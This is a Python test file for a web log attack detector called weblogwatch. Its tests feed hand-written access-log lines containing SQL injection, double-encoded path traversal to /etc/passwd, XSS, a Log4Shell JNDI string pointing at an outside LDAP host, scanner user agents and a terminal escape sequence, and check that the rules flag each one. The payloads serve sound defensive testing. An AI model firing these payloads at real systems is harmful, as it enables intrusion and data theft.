"""
Tests for weblogwatch.

Most of these feed single, hand written log lines through the parser and the
detector, so each test shows exactly what one rule is supposed to catch. The
last few run the whole thing on the committed sample log.

Run with:
    python tests/test_detector.py
"""

import io
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from weblogwatch.detector import analyze, decode, match_request
from weblogwatch.parser import parse_line, parse_lines, read_log
from weblogwatch.reporter import print_report
from weblogwatch.rules import Severity

SAMPLE = Path(__file__).parent.parent / "sample_logs" / "access.log"
UA = "Mozilla/5.0"


def mk(path, status=200, ua=UA, ip="192.0.2.1"):
    """Builds one combined format log line and parses it."""
    raw = f'{ip} - - [15/Dec/2026:10:00:00 +0000] "GET {path} HTTP/1.1" {status} 100 "-" "{ua}"'
    req = parse_line(raw, 1)
    assert req is not None, raw
    return req


def categories(path, **kw):
    return {h.rule.category for h in match_request(mk(path, **kw))}


# ---------- parser ----------

def test_parses_combined_format():
    r = mk("/index.php?id=1", status=404, ua="curl/8.0")
    assert r.ip == "192.0.2.1"
    assert r.method == "GET"
    assert r.path == "/index.php?id=1"
    assert r.status == 404
    assert r.user_agent == "curl/8.0"
    assert r.time is not None


def test_parses_common_format_without_ua():
    r = parse_line('192.0.2.1 - - [15/Dec/2026:10:00:00 +0000] "GET / HTTP/1.0" 200 12', 1)
    assert r is not None
    assert r.user_agent == ""


def test_garbage_lines_are_skipped_not_fatal():
    reqs, skipped = parse_lines(["not a log line\n", "", "also nope\n"])
    assert reqs == []
    assert skipped == 2


# ---------- rules ----------

def test_clean_request_matches_nothing():
    assert categories("/blog/first-post") == set()
    assert categories("/search?q=red+shoes") == set()


def test_detects_union_select():
    assert "sqli" in categories("/p?id=1%20UNION%20ALL%20SELECT%20NULL")


def test_detects_time_based_sqli():
    assert "sqli" in categories("/p?id=1%20AND%20SLEEP(5)")


def test_detects_double_encoded_traversal():
    # %252e%252e%252f decodes to %2e%2e%2f, which decodes to ../
    assert decode("%252e%252e%252f") == "../"
    assert "traversal" in categories("/f?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd")


def test_detects_xss():
    assert "xss" in categories("/s?q=%3Cscript%3Ealert(1)%3C/script%3E")
    assert "xss" in categories("/s?q=%3Cimg%20src=x%20onerror=alert(1)%3E")


def test_detects_log4shell_in_user_agent():
    hits = match_request(mk("/", ua="${jndi:ldap://203.0.113.99/a}"))
    assert any(h.rule.severity == Severity.CRITICAL for h in hits)


def test_detects_scanner_user_agent():
    assert "scanner" in categories("/", ua="sqlmap/1.8 (https://sqlmap.org)")
    assert "scanner" in categories("/", ua="Nuclei - Open-source project")


def test_rules_are_case_insensitive():
    assert "sqli" in categories("/p?id=1%20uNiOn%20SeLeCt%201")


# ---------- scoring ----------

def test_attack_that_got_a_200_is_bumped_up():
    req = mk("/p?id=1%20UNION%20SELECT%201", status=200)
    report = analyze([req])
    ip = report.flagged[0]
    assert ip.landed_hits
    # UNION SELECT is HIGH on its own, a 200 makes it CRITICAL
    assert ip.severity == Severity.CRITICAL


def test_failed_attack_is_not_bumped():
    report = analyze([mk("/p?id=1%20UNION%20SELECT%201", status=500)])
    assert report.flagged[0].severity == Severity.HIGH


def test_many_404s_count_as_path_guessing():
    reqs = [mk(f"/guess{i}", status=404, ip="198.51.100.1") for i in range(25)]
    report = analyze(reqs, not_found_threshold=20)
    assert report.flagged[0].path_guessing
    assert "bruteforce-paths" in report.flagged[0].categories


def test_a_few_404s_are_normal():
    reqs = [mk("/favicon.ico", status=404) for _ in range(3)]
    assert analyze(reqs).flagged == []


# ---------- output safety ----------

def test_escape_codes_from_the_log_are_not_printed():
    # A user agent with a terminal escape sequence in it. If printed raw it
    # could clear the screen or fake output.
    evil = "/p?id=1%20UNION%20SELECT%201\x1b[2J"
    report = analyze([mk(evil)])
    buf = io.StringIO()
    real = sys.stdout
    sys.stdout = buf
    try:
        print_report(report)
    finally:
        sys.stdout = real
    # Our own colors use \033[ too, so check the attacker's one specifically.
    assert "\x1b[2J" not in buf.getvalue()


# ---------- the sample log end to end ----------

def test_sample_log_flags_all_four_attackers():
    reqs, skipped = parse_lines(read_log(str(SAMPLE)))
    report = analyze(reqs, skipped)
    flagged = {ip.ip for ip in report.flagged}
    assert flagged == {"203.0.113.66", "198.51.100.23", "192.0.2.44", "203.0.113.9"}
    assert skipped == 2


def test_sample_log_worst_first():
    reqs, skipped = parse_lines(read_log(str(SAMPLE)))
    report = analyze(reqs, skipped)
    # Both sqlmap (UNION SELECT got a 200) and the Log4Shell sender are
    # CRITICAL, and they should sit at the top.
    top_two = {ip.ip for ip in report.flagged[:2]}
    assert top_two == {"203.0.113.66", "192.0.2.44"}
    assert all(ip.severity == Severity.CRITICAL for ip in report.flagged[:2])


if __name__ == "__main__":
    tests = [v for k, v in list(globals().items()) if k.startswith("test_") and callable(v)]
    for t in tests:
        t()
    print(f"All {len(tests)} tests passed.")
